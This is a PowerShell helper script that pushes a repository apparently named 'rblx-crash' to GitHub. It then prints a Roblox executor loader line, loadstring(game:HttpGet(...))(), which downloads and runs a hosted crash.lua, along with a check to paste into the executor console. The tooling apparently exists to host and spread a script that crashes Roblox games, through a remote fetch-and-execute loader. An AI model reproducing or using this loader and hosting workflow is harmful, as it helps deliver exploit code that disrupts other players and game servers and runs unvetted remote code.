$ErrorActionPreference = "Stop"
Set-Location -Path $PSScriptRoot

$user = Read-Host "GitHub username"
$repo = Read-Host "Repo name on GitHub (create it first, empty + public) [rblx-crash]"
if (-not $repo) { $repo = "rblx-crash" }

$url = "https://github.com/$user/$repo.git"
git remote get-url origin 2>$null | Out-Null
if ($LASTEXITCODE -eq 0) { git remote set-url origin $url } else { git remote add origin $url }

git push -u origin main
if ($LASTEXITCODE -ne 0) { throw "push failed - auth or repo missing" }

$raw = "https://raw.githubusercontent.com/$user/$repo/main/crash.lua"
Write-Host ""
Write-Host "pushed. loader line:"
Write-Host ('loadstring(game:HttpGet("{0}"))()' -f $raw)
Write-Host ""
Write-Host "hosted check (paste in executor console, expect $((Get-Item crash.lua).Length)):"
Write-Host ('print(#game:HttpGet("{0}"))' -f $raw)
